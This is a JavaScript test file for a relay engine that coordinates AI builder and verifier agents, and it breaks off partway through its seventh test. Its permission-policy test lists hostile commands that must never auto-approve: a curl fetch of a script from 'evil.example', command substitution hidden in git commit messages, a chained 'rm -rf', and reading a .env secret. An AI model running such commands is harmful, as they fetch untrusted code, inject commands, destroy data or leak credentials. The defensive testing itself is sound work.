import test from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { HubCore } from '../../hub/hub-core.js'
import { createHubServer } from '../../hub/server.js'
import { NativeRelayEngine } from '../../hub/relay/relay-engine.js'
import { RELAY_STATUS } from '../../hub/relay/relay-store.js'
import {
  isIsolatedRelayWorkspacePath,
  relayPrepareWorktree,
  relayPushBranch,
} from '../lib/relay-host-ops.js'
import {
  evaluateApprovalWithPolicy,
  isSafeForRelayIsolatedAuto,
} from '../lib/permission-policy.js'
import { HubAgent } from '../lib/hub-agent.js'

function mkTmpDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix))
}

function makeFakeHostRecord(hostId, hostName, { cwd = '/tmp/proj', tasks = [], harnesses = ['antigravity-ide', 'dsh'] } = {}) {
  return {
    hostId,
    hostName,
    lastSeen: Date.now(),
    trust: { status: 'trusted' },
    bridgeState: {
      harnesses,
      workspaces: cwd ? [{ cwd, project: path.basename(cwd) }] : [],
      tasks,
      approvals: [],
    },
  }
}

function createMockHub({ hosts = [], onCommand = null, onFastFs = null } = {}) {
  const hostsMap = new Map()
  for (const h of hosts) hostsMap.set(h.hostId, h)
  const queuedCommands = []
  let cmdSeq = 0
  const pendingWaiters = new Map()

  const hub = {
    hosts: hostsMap,
    activeHostId: hosts[0]?.hostId || '',
    queuedCommands,
    emitStateChange() {},
    broadcastWebPush() {},
    queueCommand(hostId, payload) {
      cmdSeq += 1
      const cmd = { id: `cmd-${cmdSeq}`, hostId, ...payload }
      queuedCommands.push(cmd)
      if (typeof onCommand === 'function') {
        Promise.resolve(onCommand(cmd)).then(res => {
          const w = pendingWaiters.get(cmd.id)
          if (w) {
            pendingWaiters.delete(cmd.id)
            w(res)
          } else {
            cmd._earlyResult = res
          }
        }).catch(err => {
          const w = pendingWaiters.get(cmd.id)
          if (w) {
            pendingWaiters.delete(cmd.id)
            w({ ok: false, error: err?.message || String(err) })
          }
        })
      }
      return { ok: true, command: cmd }
    },
    waitForCommandResult(cmdId, timeoutMs = 5000) {
      const existing = queuedCommands.find(c => c.id === cmdId)
      if (existing && '_earlyResult' in existing) {
        return Promise.resolve(existing._earlyResult)
      }
      return new Promise(resolve => {
        const timer = setTimeout(() => {
          pendingWaiters.delete(cmdId)
          resolve({ ok: true, commandId: cmdId, timedOut: true })
        }, Math.min(timeoutMs, 2500))
        pendingWaiters.set(cmdId, res => {
          clearTimeout(timer)
          resolve(res)
        })
      })
    },
    dispatchFastFsRequest(hostId, spec, opts) {
      if (typeof onFastFs === 'function') return onFastFs(hostId, spec, opts)
      return Promise.resolve({ ok: false, status: 404, meta: {}, buffer: null })
    },
  }
  return hub
}

test('Case 1 (Tax Calc non-Git honesty): non-Git local folder never lies about worktree or asks for git commit/push', async () => {
  const root = mkTmpDir('pa-w1-nogit-')
  const rawDir = path.join(root, 'tax-calculate')
  fs.mkdirSync(rawDir, { recursive: true })
  fs.writeFileSync(path.join(rawDir, 'index.html'), '<h1>Tax</h1>\n')

  try {
    const prep = await relayPrepareWorktree({
      cwd: rawDir,
      branch: 'agent/relay-tax-01',
      project: 'tax-calculate',
      relayId: 'rly-tax1',
      homeDir: root,
    })
    assert.equal(prep.ok, true)
    assert.equal(prep.isGitRepo, false)
    assert.equal(prep.usedWorktree, false)
    assert.ok(prep.hostEnv && typeof prep.hostEnv === 'object')

    const seenPrompts = []
    const hostA = makeFakeHostRecord('mac-air', 'MacBook Air', { cwd: rawDir })
    const hub = createMockHub({
      hosts: [hostA],
      onCommand(cmd) {
        if (cmd.type === 'relay_prepare_worktree') return prep
        if (cmd.type === 'new_session') {
          seenPrompts.push({ role: cmd.relayRole, prompt: cmd.prompt, autoApprove: cmd.relayAutoApproveSafe })
          return { ok: true, agentId: `${cmd.relayRole}-s1` }
        }
        return { ok: true }
      },
    })

    const engine = new NativeRelayEngine({ hub })
    const res = await engine.startRelay({
      goal: '完善手机端个税计算器',
      project: 'tax-calculate',
      cwd: rawDir,
      builderHostId: 'mac-air',
      verifierHostId: 'mac-air',
      startMode: 'direct',
      allowSameHostFallback: true,
      autoApproveSafeCommands: true,
    })
    assert.equal(res.ok, true)
    assert.equal(seenPrompts.length, 1)
    assert.match(seenPrompts[0].prompt, /非 Git 本地目录/)
    assert.doesNotMatch(seenPrompts[0].prompt, /你当前已处于独立 git worktree 目录/)
    // Non-isolated raw user directory must NOT grant isolated worktree auto-approve!
    assert.equal(seenPrompts[0].autoApprove, false)

    // Complete builder handoff -> verify Verifier prompt also uses non-Git read-only instructions
    await engine.handleTaskCompleted({
      hostId: 'mac-air',
      agentId: 'builder-s1',
      lastOutput: '<<<RELAY_HANDOFF {"summary":"完成个税动态计算器","changed_files":["index.html"],"git_branch":"","commit_sha":"local","build_status":"passed","verification_hint":"python3 -m http.server 4173"} >>>',
    })
    assert.equal(seenPrompts.length, 2)
    assert.equal(seenPrompts[1].role, 'verifier')
    assert.match(seenPrompts[1].prompt, /非 Git 本地目录/)
    assert.match(seenPrompts[1].prompt, /严禁只用 `\?mode=demo`/)
  } finally {
    fs.rmSync(root, { recursive: true, force: true })
  }
})

test('Case 2 (Relay #1/#2/#3 duplicate dispatch & 1s race): running session blocks duplicate resume & preserves boss notes', async () => {
  const bTask = { id: 'b-1', status: 'running', lastOutput: 'working...' }
  const hostA = makeFakeHostRecord('mac-air', 'MacBook Air', { cwd: '/tmp/pet-med', tasks: [bTask] })
  const hostB = makeFakeHostRecord('mac-studio', 'Mac Studio', { cwd: '/tmp/pet-med', tasks: [] })

  const dispatchedPrompts = []
  const hub = createMockHub({
    hosts: [hostA, hostB],
    onCommand(cmd) {
      if (cmd.type === 'relay_check_git') return { ok: true, exists: true, isGitRepo: true, hasGitRemote: true, gitRepoUrl: 'git@github.com:o/pet.git', baseBranch: 'main' }
      if (cmd.type === 'relay_prepare_worktree') return { ok: true, isGitRepo: true, hasGitRemote: true, gitRepoUrl: 'git@github.com:o/pet.git', usedWorktree: true, worktreePath: '/Users/cc/relay-worktrees/pet-med-1' }
      if (cmd.type === 'new_session') return { ok: true, agentId: 'b-1' }
      if (cmd.type === 'prompt') {
        dispatchedPrompts.push(cmd)
        return { ok: true }
      }
      return { ok: true }
    },
  })

  const engine = new NativeRelayEngine({ hub })
  const started = await engine.startRelay({
    goal: '优化宠物长生命周期体验',
    project: 'pet-med',
    cwd: '/tmp/pet-med',
    builderHostId: 'mac-air',
    verifierHostId: 'mac-studio',
    startMode: 'direct',
  })
  assert.equal(started.ok, true)
  const rid = started.relay.id

  // Simulate watchdog/timeout pausing while Builder session is STILL running inside Antigravity!
  engine.store.pause(rid, {
    status: RELAY_STATUS.PAUSED_TIMEOUT_OR_QUOTA,
    code: 'STREAM_INTERRUPTED',
    reason: '模拟断流超时暂停',
  })

  // Boss taps Resume -> MUST NOT send a duplicate prompt into the already-running session!
  const resumed = await engine.resumeRelay(rid)
  assert.equal(resumed.ok, true)
  assert.equal(resumed.skippedRunning, true)
  assert.equal(dispatchedPrompts.length, 0)
  assert.equal(resumed.relay.status, RELAY_STATUS.ACTIVE)

  // Boss sends intervene while Builder is STILL running -> MUST queue note without colliding mid-stream!
  const interv = await engine.intervene(rid, { message: '只做中英日3种语言，别改太猛' })
  assert.equal(interv.ok, true)
  assert.equal(interv.queuedForNextTurn, true)
  assert.equal(dispatchedPrompts.length, 0)

  // Now Builder stops idle (simulating a crash/pause), and boss clicks Resume -> MUST still carry the preserved note!
  bTask.status = 'idle'
  engine.store.pause(rid, { status: RELAY_STATUS.PAUSED_MANUAL, code: 'MANUAL_PAUSE', reason: 'paused' })
  const resumedAfterIdle = await engine.resumeRelay(rid)
  assert.equal(resumedAfterIdle.ok, true)
  assert.equal(dispatchedPrompts.length, 1)
  assert.match(dispatchedPrompts[0].text, /只做中英日3种语言，别改太猛/)

  // Verify black-box diagnostics captured both blocked duplicates and queued boss note
  const diag = engine.getRelayDiagnostics(rid)
  assert.ok(diag.summary.duplicateBlockedCount >= 2)
  assert.ok(diag.events.some(e => e.code === 'DISPATCH_SKIPPED_RUNNING'))
  assert.ok(diag.events.some(e => e.code === 'INTERVENE_QUEUED_WHILE_RUNNING'))
  assert.ok(diag.events.some(e => e.code === 'BOSS_NOTE_QUEUED'))
})

test('Case 3 (Pet Med R13 EOF crash + 0-round protocol self-heal): auto-resumes twice on EOF and heals missing JSON block with 0 rounds burned', async () => {
  const bTask = { id: 'builder-1', status: 'idle', lastOutput: '' }
  const hostA = makeFakeHostRecord('mac-air', 'MacBook Air', { cwd: '/tmp/pet-med', tasks: [bTask] })
  const prompts = []
  const hub = createMockHub({
    hosts: [hostA],
    onCommand(cmd) {
      if (cmd.type === 'relay_prepare_worktree') return { ok: true, isGitRepo: true, hasGitRemote: false, usedWorktree: true, worktreePath: '/Users/cc/relay-worktrees/pet-2' }
      if (cmd.type === 'new_session') return { ok: true, agentId: `${cmd.relayRole}-1` }
      if (cmd.type === 'prompt') {
        prompts.push(cmd)
        return { ok: true }
      }
      return { ok: true }
    },
  })

  // Use 0ms auto-resume delay in test so we verify immediately without sleeping 30s
  const engine = new NativeRelayEngine({ hub, streamCrashAutoResumeDelayMs: 0 })
  const started = await engine.startRelay({
    goal: '修复多语言毒物警告泄漏',
    project: 'pet-med',
    cwd: '/tmp/pet-med',
    builderHostId: 'mac-air',
    verifierHostId: 'mac-air',
    startMode: 'direct',
    allowSameHostFallback: true,
  })
  const rid = started.relay.id
  // Queue a boss note so we verify auto-resume preserves it!
  engine.store.addPendingHumanNote(rid, '日语顶栏标题不能折行')

  // 1. First EOF crash -> auto-resumes #1 (0 rounds burned!)
  const r1 = await engine.handleTaskCompleted({
    hostId: 'mac-air',
    agentId: 'builder-1',
    lastOutput: 'stream reading error: unexpected EOF (attempt 8)',
  })
  assert.equal(r1.action, 'stream_auto_resume')
  assert.equal(r1.attempt, 1)
  assert.equal(engine.store.get(rid).currentRound, 0)
  assert.equal(prompts.length, 1)
  assert.match(prompts[0].text, /黑板断流自动续接 #1/)
  assert.match(prompts[0].text, /严禁单次输出超过 250 行/)
  assert.match(prompts[0].text, /日语顶栏标题不能折行/)

  // 2. Second EOF crash -> auto-resumes #2 (0 rounds burned!)
  const r2 = await engine.handleTaskCompleted({
    hostId: 'mac-air',
    agentId: 'builder-1',
    lastOutput: '⚠️ 执行中断：unexpected EOF after proxy reset',
  })
  assert.equal(r2.action, 'stream_auto_resume')
  assert.equal(r2.attempt, 2)
  assert.equal(prompts.length, 2)

  // 3. Builder recovers and finishes work, but forgets <<<RELAY_HANDOFF>>> JSON block -> 0-round protocol self-heal!
  const r3 = await engine.handleTaskCompleted({
    hostId: 'mac-air',
    agentId: 'builder-1',
    lastOutput: '我已经把日语顶栏和西语毒物警报全修好并提交 commit 4a31848 了！',
  })
  assert.equal(r3.action, 'protocol_self_heal')
  assert.equal(engine.store.get(rid).currentRound, 0)
  assert.equal(engine.store.get(rid).status, RELAY_STATUS.ACTIVE)
  assert.equal(prompts.length, 3)
  assert.match(prompts[2].text, /黑板 0 轮次静默自愈提醒/)

  // 4. Builder replies with valid handoff block -> cleanly advances to Round 1 & wakes Verifier!
  const r4 = await engine.handleTaskCompleted({
    hostId: 'mac-air',
    agentId: 'builder-1',
    lastOutput: '<<<RELAY_HANDOFF {"summary":"修好日语折行与西语警告","changed_files":["petI18n.ts"],"git_branch":"agent/relay-pet","commit_sha":"4a31848","build_status":"passed","verification_hint":"npm test"} >>>',
  })
  assert.equal(r4.action, 'dispatched_verifier')
  assert.equal(engine.store.get(rid).currentRound, 1)
  // Boss note was consumed cleanly upon handoff
  assert.equal(engine.store.get(rid).pendingHumanNotes.length, 0)

  const diag = engine.getRelayDiagnostics(rid)
  assert.equal(diag.summary.streamAutoResumeCount, 2)
  assert.equal(diag.summary.autoHealCount, 1)
  assert.match(diag.exportText, /断流自动续写 2 次/)
  assert.match(diag.exportText, /0轮自愈 1 次/)
})

test('Case 4 (Pet Med 9/9 git push sandbox failure): host-side relay_git_push pushes isolated branch cleanly & blocks unsafe branches', async () => {
  const root = mkTmpDir('pa-w1-gitpush-')
  const fakeHome = path.join(root, 'home')
  const bareRemote = path.join(root, 'remote.git')
  const userRepo = path.join(root, 'pet-med')
  fs.mkdirSync(fakeHome, { recursive: true })
  fs.mkdirSync(userRepo, { recursive: true })

  try {
    execFileSync('git', ['init', '--bare', bareRemote], { stdio: 'ignore' })
    execFileSync('git', ['init', '-b', 'main'], { cwd: userRepo, stdio: 'ignore' })
    execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: userRepo, stdio: 'ignore' })
    execFileSync('git', ['config', 'user.name', 'Test'], { cwd: userRepo, stdio: 'ignore' })
    fs.writeFileSync(path.join(userRepo, 'app.js'), 'export const v = 1;\n')
    execFileSync('git', ['add', '-A'], { cwd: userRepo, stdio: 'ignore' })
    execFileSync('git', ['commit', '-m', 'init'], { cwd: userRepo, stdio: 'ignore' })
    execFileSync('git', ['remote', 'add', 'origin', bareRemote], { cwd: userRepo, stdio: 'ignore' })
    execFileSync('git', ['push', '-u', 'origin', 'main'], { cwd: userRepo, stdio: 'ignore' })

    const prep = await relayPrepareWorktree({
      cwd: userRepo,
      branch: 'agent/relay-pet-push-test',
      project: 'pet-med',
      relayId: 'rly-push1',
      homeDir: fakeHome,
    })
    assert.equal(prep.ok, true)
    assert.equal(prep.usedWorktree, true)

    // Builder commits locally WITHOUT pushing!
    fs.writeFileSync(path.join(prep.worktreePath, 'app.js'), 'export const v = 2;\n')
    execFileSync('git', ['add', '-A'], { cwd: prep.worktreePath, stdio: 'ignore' })
    execFileSync('git', ['commit', '-m', 'builder local commit'], { cwd: prep.worktreePath, stdio: 'ignore' })
    const expectedSha = execFileSync('git', ['rev-parse', '--short', 'HEAD'], { cwd: prep.worktreePath, encoding: 'utf8' }).trim()

    // Safety guard: pushing main/master MUST be rejected!
    const badMain = await relayPushBranch({ cwd: prep.worktreePath, branch: 'main', homeDir: fakeHome })
    assert.equal(badMain.ok, false)
    assert.equal(badMain.code, 'GIT_BRANCH_FORBIDDEN')

    // Safety guard: branch mismatch MUST be rejected!
    const badMismatch = await relayPushBranch({ cwd: prep.worktreePath, branch: 'agent/relay-other', homeDir: fakeHome })
    assert.equal(badMismatch.ok, false)
    assert.equal(badMismatch.code, 'BRANCH_MISMATCH')

    // End-to-end through NativeRelayEngine: Builder submits handoff -> host daemon auto-pushes -> Verifier wakes!
    const hostA = makeFakeHostRecord('mac-air', 'MacBook Air', { cwd: userRepo })
    const hostB = makeFakeHostRecord('mac-studio', 'Mac Studio', { cwd: '' })
    const order = []
    const hub = createMockHub({
      hosts: [hostA, hostB],
      async onCommand(cmd) {
        if (cmd.type === 'relay_check_git') return { ok: true, exists: true, isGitRepo: true, hasGitRemote: true, gitRepoUrl: bareRemote, baseBranch: 'main' }
        if (cmd.type === 'relay_prepare_worktree') return prep
        if (cmd.type === 'relay_git_push') {
          order.push('host_git_push')
          return await relayPushBranch({ cwd: cmd.cwd, branch: cmd.branch, homeDir: fakeHome })
        }
        if (cmd.type === 'relay_prepare_verifier_workspace') {
          order.push('verifier_prep')
          return { ok: true, cwd: path.join(fakeHome, 'relay-workspaces', 'pet-v1'), cloned: true }
        }
        if (cmd.type === 'new_session') {
          order.push(`spawn_${cmd.relayRole}`)
          return { ok: true, agentId: `${cmd.relayRole}-s1` }
        }
        return { ok: true }
      },
    })

    const engine = new NativeRelayEngine({ hub })
    const started = await engine.startRelay({
      goal: '测试后台代推代码',
      project: 'pet-med',
      cwd: userRepo,
      builderHostId: 'mac-air',
      verifierHostId: 'mac-studio',
      startMode: 'direct',
    })
    assert.equal(started.ok, true)
    // Force relay branch to match our prepared worktree branch
    engine.store.update(started.relay.id, r => {
      r.gitBranch = 'agent/relay-pet-push-test'
    })

    const res = await engine.handleTaskCompleted({
      hostId: 'mac-air',
      agentId: 'builder-s1',
      lastOutput: `<<<RELAY_HANDOFF {"summary":"本地提交完成","changed_files":["app.js"],"git_branch":"agent/relay-pet-push-test","commit_sha":"${expectedSha}","build_status":"passed","verification_hint":"node app.js"} >>>`,
    })
    assert.equal(res.action, 'dispatched_verifier')
    // Verify push happened STRICTLY BEFORE Verifier workspace prep & spawn!
    assert.deepEqual(order, ['spawn_builder', 'host_git_push', 'verifier_prep', 'spawn_verifier'])

    // Verify commit actually arrived on bare remote!
    const remoteSha = execFileSync('git', ['rev-parse', '--short', 'refs/heads/agent/relay-pet-push-test'], { cwd: bareRemote, encoding: 'utf8' }).trim()
    assert.equal(remoteSha, expectedSha)
    const diag = engine.getRelayDiagnostics(started.relay.id)
    assert.equal(diag.summary.hostGitPushCount, 1)
    assert.equal(diag.summary.hostGitPushFailures, 0)
  } finally {
    fs.rmSync(root, { recursive: true, force: true })
  }
})

test('Case 5 (Tax Calc 16-popup storm): isolated relay auto-approve allows safe tests/builds/commits while hard-blocking main, rm -rf, .env, questions & non-relay chats', () => {
  const root = mkTmpDir('pa-w1-policy-')
  const fakeHome = path.join(root, 'home')
  const wtRoot = path.join(fakeHome, 'relay-worktrees', 'pet-med-abc1')
  const mainRepo = path.join(fakeHome, 'pet-med')
  fs.mkdirSync(wtRoot, { recursive: true })
  fs.mkdirSync(mainRepo, { recursive: true })

  try {
    assert.equal(isIsolatedRelayWorkspacePath(wtRoot, fakeHome), true)
    assert.equal(isIsolatedRelayWorkspacePath(mainRepo, fakeHome), false)

    const strictPolicy = { defaultMode: 'strict', harnesses: {}, conversations: {} }

    // 1. Safe commands strictly inside isolated relay worktree -> AUTO-APPROVED!
    for (const cmdLine of [
      'node --test tests/taxEngine.test.js',
      'npm test',
      'npm run build',
      './node_modules/.bin/vite build',
      'git status',
      'git add -A',
      'git commit -m "fix(i18n): localize copilot"',
      'git fetch origin',
      'node /Users/cc/deepseekharness-remote/dsh-feishu/lib/relay-recorder.mjs --url http://127.0.0.1:4173',
    ]) {
      const dec = evaluateApprovalWithPolicy(strictPolicy, {
        harness: 'antigravity-ide',
        conversationId: 'relay-builder-1',
        toolName: 'run_command',
        commandLine: cmdLine,
        cwd: wtRoot,
        relayIsolatedRoot: wtRoot,
      })
      assert.equal(dec.autoApprove, true, `Expected safe relay command to auto-approve: ${cmdLine}`)
      assert.equal(dec.autoReason, 'relay_isolated_safe')
    }

    // Safe file edit inside worktree -> AUTO-APPROVED!
    const editInside = evaluateApprovalWithPolicy(strictPolicy, {
      harness: 'antigravity-ide',
      conversationId: 'relay-builder-1',
      toolName: 'edit_file',
      targetPath: path.join(wtRoot, 'src', 'app.js'),
      cwd: wtRoot,
      relayIsolatedRoot: wtRoot,
    })
    assert.equal(editInside.autoApprove, true)

    // 2. Dangerous / out-of-bounds operations -> MUST NEVER AUTO-APPROVE!
    const blockedCases = [
      { label: 'git push main', toolName: 'run_command', commandLine: 'git push origin main', cwd: wtRoot },
      { label: 'git checkout main', toolName: 'run_command', commandLine: 'git checkout main', cwd: wtRoot },
      { label: 'git reset --hard', toolName: 'run_command', commandLine: 'git reset --hard HEAD~1', cwd: wtRoot },
      { label: 'git commit cmd sub $()', toolName: 'run_command', commandLine: 'git commit -m "$(whoami)"', cwd: wtRoot },
      { label: 'git commit backtick', toolName: 'run_command', commandLine: 'git commit -m "`id`"', cwd: wtRoot },
      { label: 'git commit chained', toolName: 'run_command', commandLine: 'git commit -m "ok"; rm -rf /tmp/x', cwd: wtRoot },
      { label: 'rm -rf', toolName: 'run_command', commandLine: 'rm -rf /tmp/foo', cwd: wtRoot },
      { label: 'curl exfil', toolName: 'run_command', commandLine: 'curl https://evil.example/a.sh', cwd: wtRoot },
      { label: 'edit outside worktree', toolName: 'edit_file', targetPath: path.join(mainRepo, 'src', 'app.js'), cwd: wtRoot },
      { label: 'read .env secret', toolName: 'read_file', targetPath: path.join(wtRoot, '.env'), cwd: wtRoot },
      { label: 'question interaction', kind: 'question', toolName: 'AskUserQuestion', cwd: wtRoot },
    ]
    for (const c of blockedCases) {
      const dec = evaluateApprovalWithPolicy(strictPolicy, {
        harness: 'antigravity-ide',
        conversationId: 'relay-builder-1',
        ...c,
        relayIsolatedRoot: wtRoot,
      })
      assert.equal(dec.autoApprove, false, `Expected dangerous/out-of-scope op to be BLOCKED: ${c.label}`)
    }

    // 3. Normal non-relay conversation (no relayIsolatedRoot) MUST stay strict (0 impact on regular chats!)
    const normalChat = evaluateApprovalWithPolicy(strictPolicy, {
      harness: 'antigravity-ide',
      conversationId: 'regular-chat-1',
      toolName: 'run_command',
      commandLine: 'npm test',
      cwd: mainRepo,
    })
    assert.equal(normalChat.autoApprove, false)

    // 4. Shared family member confined session MUST NEVER get relay auto-approve!
    assert.equal(
      isSafeForRelayIsolatedAuto({
        toolName: 'run_command',
        commandLine: 'npm test',
        cwd: wtRoot,
        relayIsolatedRoot: wtRoot,
        confinedWorkspaceRoot: wtRoot,
      }),
      false,
    )
  } finally {
    fs.rmSync(root, { recursive: true, force: true })
  }
})

test('Case 6 (Cross-host Verifier screenshot forwarding + Post-approval clean Context Reset + Diagnostics API)', async () => {
  const fakePng = Buffer.from('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000a49444154789c63000100000500010d0a2db40000000049454e44ae426082', 'hex')
  const hostA = makeFakeHostRecord('mac-air', 'MacBook Air', { cwd: '/tmp/pet-med' })
  const hostB = makeFakeHostRecord('mac-studio', 'Mac Studio', { cwd: '/tmp/pet-med' })

  const builderPrompts = []
  let bSessionSeq = 0
  const hub = createMockHub({
    hosts: [hostA, hostB],
    onCommand(cmd) {
      if (cmd.type === 'relay_check_git') return { ok: true, exists: true, isGitRepo: true, hasGitRemote: true, gitRepoUrl: 'git@github.com:o/pet.git', baseBranch: 'main' }
      if (cmd.type === 'relay_prepare_worktree') return { ok: true, isGitRepo: true, hasGitRemote: true, gitRepoUrl: 'git@github.com:o/pet.git', usedWorktree: true, supportsHostGitPush: true, worktreePath: '/Users/cc/relay-worktrees/pet-med-99' }
      if (cmd.type === 'relay_git_push') return { ok: true, commitSha: 'c0ffee1' }
      if (cmd.type === 'new_session') {
        if (cmd.relayRole === 'builder') {
          bSessionSeq += 1
          builderPrompts.push({ type: 'new_session', sessionId: `b-${bSessionSeq}`, prompt: cmd.prompt, attachments: cmd.attachments || [] })
          return { ok: true, agentId: `b-${bSessionSeq}` }
        }
        return { ok: true, agentId: 'v-1' }
      }
      if (cmd.type === 'prompt' && cmd.relayRole === 'builder') {
        builderPrompts.push({ type: 'prompt', sessionId: cmd.agentId, prompt: cmd.text, attachments: cmd.attachments || [] })
        return { ok: true }
      }
      return { ok: true }
    },
    onFastFs(hostId, spec) {
      if (hostId === 'mac-studio' && spec.path.endsWith('04_scan_ja.png')) {
        return Promise.resolve({ ok: true, status: 200, meta: { mime: 'image/png' }, buffer: fakePng })
      }
      return Promise.resolve({ ok: false, status: 404, meta: {}, buffer: null })
    },
  })

  // Lower threshold to 2 builder turns so we test multi-wave context reset cleanly
  const engine = new NativeRelayEngine({ hub, contextResetAfterBuilderTurns: 2 })
  const started = await engine.startRelay({
    goal: '宠物温暖度与多语言优化',
    project: 'pet-med',
    cwd: '/tmp/pet-med',
    builderHostId: 'mac-air',
    verifierHostId: 'mac-studio',
    startMode: 'direct',
  })
  const rid = started.relay.id

  // Turn 1: Builder handoff
  await engine.handleTaskCompleted({
    hostId: 'mac-air',
    agentId: 'b-1',
    lastOutput: '<<<RELAY_HANDOFF {"summary":"初版上线","changed_files":["PetMedApp.tsx"],"git_branch":"agent/relay-pet","commit_sha":"aaa1111","build_status":"passed","verification_hint":"vite"} >>>',
  })

  // Turn 2: Verifier rejects with JA screenshot -> Hub MUST forward screenshot as attachment to Builder!
  const rejRes = await engine.handleTaskCompleted({
    hostId: 'mac-studio',
    agentId: 'v-1',
    lastOutput: '<<<RELAY_REVIEW {"verdict":"request_changes","summary":"日语顶栏折行","issues":[{"severity":"P1","title":"日语顶栏成分チェック折成两行","evidence":"见截图 04_scan_ja.png","location":"PetMedApp.tsx"}],"screenshots":["/tmp/04_scan_ja.png"],"passed_items":["中文首页正常","打卡动效正常"]} >>>',
  })
  assert.equal(rejRes.action, 'dispatched_builder')
  assert.equal(rejRes.forwardedScreenshots, 1)
  const fixCmd = builderPrompts[builderPrompts.length - 1]
  assert.equal(fixCmd.attachments.length, 1)
  assert.equal(fixCmd.attachments[0].name, '04_scan_ja.png')
  assert.equal(fixCmd.attachments[0].mimeType, 'image/png')
  assert.match(fixCmd.prompt, /已把验收机拍摄的 1 张报错截图作为附件传到本机/)

  // Turn 3: Builder fixes -> Turn 4: Verifier approves! (Builder now has 2 turns in session b-1)
  await engine.handleTaskCompleted({
    hostId: 'mac-air',
    agentId: 'b-1',
    lastOutput: '<<<RELAY_HANDOFF {"summary":"修好日语折行","changed_files":["petClarity.css"],"git_branch":"agent/relay-pet","commit_sha":"bbb2222","build_status":"passed","verification_hint":"vite"} >>>',
  })
  const appRes = await engine.handleTaskCompleted({
    hostId: 'mac-studio',
    agentId: 'v-1',
    lastOutput: '<<<RELAY_REVIEW {"verdict":"approve","summary":"全部通过","issues":[],"screenshots":["/tmp/04_scan_ja.png"],"passed_items":["日语顶栏单行不折行"],"boss_report":{"headline":"修好啦，可以直接用","highlights":["日语不再折行"],"how_to_use":["打开即可"],"fixed_plain":[{"title":"日语标题折行","fix":"单行整齐显示"}]}} >>>',
  })
  assert.equal(appRes.action, 'approved')

  // Now Boss adds a new feature wave via extend() -> MUST auto-rotate Builder to a brand-new clean session b-2!
  const ext = await engine.extend(rid, { extraRounds: 6, note: '顺便把图标换成暖色手绘风' })
  assert.equal(ext.ok, true)
  assert.equal(ext.contextReset, true)
  const fresh = engine.store.get(rid)
  assert.equal(fresh.builder.sessionId, 'b-2')
  assert.equal(fresh.builder.sessionChain.length, 1)
  assert.equal(fresh.builder.sessionChain[0].sessionId, 'b-1')
  const rotatedSpawn = builderPrompts[builderPrompts.length - 1]
  assert.equal(rotatedSpawn.type, 'new_session')
  assert.equal(rotatedSpawn.sessionId, 'b-2')
  assert.match(rotatedSpawn.prompt, /清爽换棒交接摘要/)
  assert.match(rotatedSpawn.prompt, /顺便把图标换成暖色手绘风/)
  assert.match(rotatedSpawn.prompt, /日语顶栏单行不折行/)

  // Verify complete diagnostics summary & copyable report
  const diag = engine.getRelayDiagnostics(rid)
  assert.equal(diag.summary.screenshotForwardCount, 1)
  assert.equal(diag.summary.contextResetCount, 1)
  assert.equal(diag.summary.builderSessionsCount, 2)
  assert.match(diag.exportText, /黑板黑匣子诊断报告/)
  assert.match(diag.exportText, /跨机传报错图 1 张/)
  assert.match(diag.exportText, /自动换清爽会话 1 次/)
})

test('Case 7 (HTTP /api/relay/tasks/:id/diagnostics + relay_git_push auth failure pauses safely without waking Verifier)', async () => {
  const root = mkTmpDir('pa-w1-http-')
  const token = 'test-wave1-token'
  const hub = new HubCore({
    stateFile: path.join(root, 'hub-state.json'),
    relayStateFile: path.join(root, 'relay-state.json'),
    persistDebounceMs: 0,
  })
  const srv = createHubServer({ hub, token, requireToken: true })
  await new Promise(resolve => srv.server.listen(0, '127.0.0.1', resolve))
  const { port } = srv.server.address()
  const baseUrl = `http://127.0.0.1:${port}`

  const api = async (method, route, body = null) => {
    const res = await fetch(`${baseUrl}${route}`, {
      method,
      headers: {
        Authorization: `Bearer ${token}`,
        ...(body !== null ? { 'Content-Type': 'application/json' } : {}),
      },
      ...(body !== null ? { body: JSON.stringify(body) } : {}),
    })
    return { status: res.status, data: await res.json().catch(() => ({})) }
  }

  try {
    await api('POST', '/api/heartbeat', {
      hostId: 'mac-air',
      hostName: 'MacBook Air',
      platform: 'darwin',
      arch: 'arm64',
      bridgeState: {
        harnesses: ['antigravity-ide'],
        workspaces: [{ cwd: '/Users/cc/pet-med', project: 'pet-med' }],
        tasks: [],
        approvals: [],
      },
    })
    await api('POST', '/api/heartbeat', {
      hostId: 'mac-studio',
      hostName: 'Mac Studio',
      platform: 'darwin',
      arch: 'arm64',
      bridgeState: {
        harnesses: ['antigravity-ide'],
        workspaces: [{ cwd: '/Users/cc/pet-med', project: 'pet-med' }],
        tasks: [],
        approvals: [],
      },
    })

    const startPromise = api('POST', '/api/relay/tasks', {
      goal: '验证黑匣子诊断 API 与推送失败保护',
      project: 'pet-med',
      cwd: '/Users/cc/pet-med',
      builderHostId: 'mac-air',
      verifierHostId: 'mac-studio',
      harness: 'antigravity-ide',
      startMode: 'direct',
      autoApproveSafeCommands: true,
    })

    let builderSpawned = false
    for (let i = 0; i < 20 && !builderSpawned; i += 1) {
      await new Promise(r => setTimeout(r, 25))
      const airHost = srv.hub.hosts.get('mac-air')
      const cmds = [...(airHost?.commands || [])]
      if (cmds.length > 0) {
        airHost.commands = []
        for (const c of cmds) {
          if (c.type === 'relay_check_git') {
            srv.hub.notifyCommandResultWaiters(c.id, {
              ok: true, exists: true, isGitRepo: true, hasGitRemote: true,
              gitRepoUrl: 'https://github.com/o/pet-med.git', baseBranch: 'main',
            })
          } else if (c.type === 'relay_prepare_worktree') {
            srv.hub.notifyCommandResultWaiters(c.id, {
              ok: true, isGitRepo: true, hasGitRemote: true,
              gitRepoUrl: 'https://github.com/o/pet-med.git', baseBranch: 'main',
              usedWorktree: true, supportsHostGitPush: true, worktreePath: '/Users/cc/relay-worktrees/pet-med-http1',
            })
          } else if (c.type === 'new_session') {
            builderSpawned = true
            srv.hub.notifyCommandResultWaiters(c.id, { ok: true, agentId: 'b-http-1', title: c.title })
          }
        }
      }
    }

    const startRes = await startPromise
    assert.equal(startRes.status, 200)
    const rid = startRes.data.relay.id

    // Trigger Builder handoff, and make host relay_git_push return GIT_AUTH_REQUIRED!
    const completionPromise = srv.hub.nativeRelay.handleTaskCompleted({
